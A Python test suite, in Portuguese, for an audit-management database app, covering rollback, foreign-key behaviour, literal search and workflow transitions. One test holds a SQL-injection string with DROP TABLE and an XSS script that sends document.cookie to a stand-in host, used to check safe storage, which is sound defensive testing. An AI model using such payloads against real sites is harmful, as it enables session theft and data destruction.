from datetime import date

import pytest
from sqlalchemy import Engine, func, select
from sqlalchemy.exc import IntegrityError
from sqlalchemy.orm import Session

from app.core.errors import AcessoNegadoError, ConflitoDeEstadoError, RegraDeNegocioError
from app.domain.enums import (
    Role,
    SituacaoAtividade,
    StatusAuditoria,
    StatusPOP,
    TipoBlocoPOP,
)
from app.domain.policies import (
    validar_transicao_aprovacao,
    validar_transicao_conclusao,
    validar_transicao_submissao,
)
from app.models import (
    POP,
    AnexoAuditoria,
    AtividadeAuditoria,
    Auditoria,
    Categoria,
    Filial,
    PassoPOP,
    Usuario,
)
from app.repositories.cadastros_repo import proximo_codigo_categoria, proximo_codigo_filial
from app.repositories.query_utils import LIKE_ESCAPE_CHAR, padrao_contem_like
from tests.helpers import garantir_tipo_negocio_geral


def _popular_base_minima(session: Session) -> tuple[Categoria, Filial, Usuario, POP]:
    categoria = Categoria(codigo=proximo_codigo_categoria(session), nome="Segurança Patrimonial")
    tipo_id = garantir_tipo_negocio_geral(session).id
    filial = Filial(
        codigo=proximo_codigo_filial(session),
        nome="CD Cajamar",
        cidade="Cajamar",
        tipo_negocio_id=tipo_id,
    )
    auditor = Usuario(
        codigo="AUD001",
        nome_completo="Marina Costa",
        username="marina.costa",
        senha_hash="$argon2id$v=19$m=65536,t=3,p=4$hash_ficticio_teste",
        role=Role.AUDITOR,
    )
    session.add_all([categoria, filial, auditor])
    session.flush()

    pop = POP(
        titulo="Conferência de Lacres de Doca",
        status=StatusPOP.PUBLICADO,
        categoria_id=categoria.id,
        autor_id=auditor.id,
    )
    pop.passos.append(
        PassoPOP(
            tipo=TipoBlocoPOP.TEXTO,
            conteudo="Conferir numeração física do lacre com a nota fiscal.",
            ordem=1,
        )
    )
    session.add(pop)
    session.commit()
    return categoria, filial, auditor, pop


def test_atomicidade_tudo_ou_nada_reverte_operacao_inteira_em_falha_final(
    relational_engine: Engine,
) -> None:
    """Prova rollback real no banco: se a última linha falhar, a primeira não persiste."""
    with pytest.raises(IntegrityError), Session(relational_engine) as session:
        cat = Categoria(codigo=proximo_codigo_categoria(session), nome="Auditoria Financeira")
        tipo_id = garantir_tipo_negocio_geral(session).id
        fil = Filial(
            codigo=proximo_codigo_filial(session),
            nome="Matriz Sul",
            cidade="Porto Alegre",
            tipo_negocio_id=tipo_id,
        )
        usr = Usuario(
            codigo="AUD900",
            nome_completo="Carlos Mendes",
            username="carlos.mendes",
            senha_hash="$argon2id$v=19$m=65536,t=3,p=4$hash_ficticio_teste",
            role=Role.AUDITOR,
        )
        session.add_all([cat, fil, usr])
        session.flush()

        auditoria_ok = Auditoria(
            codigo_relatorio="2026.0001",
            ano_exercicio=2026,
            numero_sequencial=1,
            data_inicio=date(2026, 11, 3),
            status=StatusAuditoria.EM_ELABORACAO,
            categoria_id=cat.id,
            filial_id=fil.id,
            realizado_por_id=usr.id,
        )
        # Segunda auditoria viola unicidade de codigo_relatorio no mesmo lote transacional
        auditoria_duplicada = Auditoria(
            codigo_relatorio="2026.0001",
            ano_exercicio=2026,
            numero_sequencial=2,
            data_inicio=date(2026, 11, 3),
            status=StatusAuditoria.EM_ELABORACAO,
            categoria_id=cat.id,
            filial_id=fil.id,
            realizado_por_id=usr.id,
        )
        session.add_all([auditoria_ok, auditoria_duplicada])
        session.commit()

    with Session(relational_engine) as verificacao:
        assert verificacao.scalar(select(func.count()).select_from(Categoria)) == 0
        assert verificacao.scalar(select(func.count()).select_from(Filial)) == 0
        assert verificacao.scalar(select(func.count()).select_from(Usuario)) == 0
        assert verificacao.scalar(select(func.count()).select_from(Auditoria)) == 0


def test_integridade_referencial_restrict_set_null_e_cascade(db_session: Session) -> None:
    categoria, filial, auditor, pop = _popular_base_minima(db_session)

    auditoria = Auditoria(
        codigo_relatorio="2026.0010",
        ano_exercicio=2026,
        numero_sequencial=10,
        data_inicio=date(2026, 11, 3),
        status=StatusAuditoria.EM_ELABORACAO,
        categoria_id=categoria.id,
        filial_id=filial.id,
        realizado_por_id=auditor.id,
    )
    db_session.add(auditoria)
    db_session.flush()

    atividade = AtividadeAuditoria(
        auditoria_id=auditoria.id,
        pop_origem_id=pop.id,
        realizado_por_id=auditor.id,
        atividade_desc=pop.titulo,
        situacao=SituacaoAtividade.SEM_IRREGULARIDADES,
    )
    anexo = AnexoAuditoria(
        auditoria_id=auditoria.id,
        enviado_por_id=auditor.id,
        nome_original="evidencia_lacre.pdf",
        nome_armazenado="550e8400-e29b-41d4-a716-446655440000.pdf",
        content_type="application/pdf",
        tamanho_bytes=24576,
    )
    db_session.add_all([atividade, anexo])
    db_session.commit()

    # 1. RESTRICT: banco impede exclusão física de Filial vinculada a auditoria histórica
    with pytest.raises(IntegrityError):
        db_session.delete(filial)
        db_session.commit()
    db_session.rollback()

    # 2. SET NULL: se um POP órfão for removido, a atividade histórica preserva seus dados
    pop_recarregado = db_session.get(POP, pop.id)
    assert pop_recarregado is not None
    db_session.delete(pop_recarregado)
    db_session.commit()

    atividade_preservada = db_session.get(AtividadeAuditoria, atividade.id)
    assert atividade_preservada is not None
    assert atividade_preservada.pop_origem_id is None
    assert atividade_preservada.atividade_desc == "Conferência de Lacres de Doca"

    # 3. CASCADE: excluir a auditoria remove suas atividades e anexos dependentes
    auditoria_recarregada = db_session.get(Auditoria, auditoria.id)
    assert auditoria_recarregada is not None
    db_session.delete(auditoria_recarregada)
    db_session.commit()

    assert db_session.scalar(select(func.count()).select_from(AtividadeAuditoria)) == 0
    assert db_session.scalar(select(func.count()).select_from(AnexoAuditoria)) == 0
    assert db_session.scalar(select(func.count()).select_from(Usuario)) == 1


def test_payloads_de_injecao_e_xss_sao_persistidos_e_buscados_literalmente(
    db_session: Session,
) -> None:
    categoria, filial, auditor, pop = _popular_base_minima(db_session)

    payload_sql = "'; DROP TABLE auditorias; -- ' OR 1=1 --"
    payload_xss = "<script>fetch('https://evil.tld?c='+document.cookie)</script>"
    payload_curingas = "Divergência de 100% no item OP_A\\B"

    passo_hostil = PassoPOP(
        pop_id=pop.id,
        tipo=TipoBlocoPOP.ALERTA,
        conteudo=f"{payload_sql} | {payload_xss}",
        ordem=2,
    )
    auditoria = Auditoria(
        codigo_relatorio="2026.0025",
        ano_exercicio=2026,
        numero_sequencial=25,
        data_inicio=date(2026, 11, 3),
        status=StatusAuditoria.EM_ELABORACAO,
        categoria_id=categoria.id,
        filial_id=filial.id,
        realizado_por_id=auditor.id,
    )
    db_session.add_all([passo_hostil, auditoria])
    db_session.flush()

    atividade = AtividadeAuditoria(
        auditoria_id=auditoria.id,
        atividade_desc=payload_curingas,
        observacao_resumo=payload_xss,
        testes_realizados=payload_sql,
        situacao=SituacaoAtividade.SEM_IRREGULARIDADES,
    )
    db_session.add(atividade)
    db_session.commit()

    db_session.expire_all()
    recuperada = db_session.get(AtividadeAuditoria, atividade.id)
    assert recuperada is not None
    assert recuperada.atividade_desc == payload_curingas
    assert recuperada.observacao_resumo == payload_xss
    assert recuperada.testes_realizados == payload_sql

    # Busca com caracteres curingas e barra invertida só encontra correspondência literal
    stmt_exato = select(AtividadeAuditoria).where(
        AtividadeAuditoria.atividade_desc.ilike(
            padrao_contem_like("100% no item OP_A\\B"),
            escape=LIKE_ESCAPE_CHAR,
        )
    )
    stmt_falso_positivo = select(AtividadeAuditoria).where(
        AtividadeAuditoria.atividade_desc.ilike(
            padrao_contem_like("100% no item OPXA\\B"),
            escape=LIKE_ESCAPE_CHAR,
        )
    )
    assert len(list(db_session.scalars(stmt_exato).all())) == 1
    assert len(list(db_session.scalars(stmt_falso_positivo).all())) == 0


def test_recusa_de_transicao_nao_altera_estado_da_entidade_em_memoria() -> None:
    auditoria = Auditoria(
        id=99,
        codigo_relatorio="2026.0099",
        ano_exercicio=2026,
        numero_sequencial=99,
        data_inicio=date(2026, 11, 3),
        status=StatusAuditoria.EM_ELABORACAO,
        categoria_id=1,
        filial_id=1,
        realizado_por_id=10,
    )

    with pytest.raises(RegraDeNegocioError):
        validar_transicao_submissao(
            status_atual=auditoria.status,
            usuario_id=10,
            usuario_role=Role.AUDITOR,
            equipe_ids=set(),
            realizado_por_id=auditoria.realizado_por_id,
            situacoes_atividades=[SituacaoAtividade.PENDENTE],
        )
    assert auditoria.status == StatusAuditoria.EM_ELABORACAO

    with pytest.raises(AcessoNegadoError):
        validar_transicao_aprovacao(
            status_atual=auditoria.status,
            revisor_id=10,
            revisor_role=Role.AUDITOR,
            equipe_ids=set(),
            realizado_por_id=auditoria.realizado_por_id,
        )
    assert auditoria.status == StatusAuditoria.EM_ELABORACAO

    with pytest.raises(ConflitoDeEstadoError):
        validar_transicao_conclusao(
            status_atual=auditoria.status,
            usuario_id=10,
            usuario_role=Role.AUDITOR,
            equipe_ids=set(),
            realizado_por_id=auditoria.realizado_por_id,
            contexto_apresentacao="Tentativa prematura de conclusão.",
        )
    assert auditoria.status == StatusAuditoria.EM_ELABORACAO
    assert auditoria.contexto_apresentacao is None
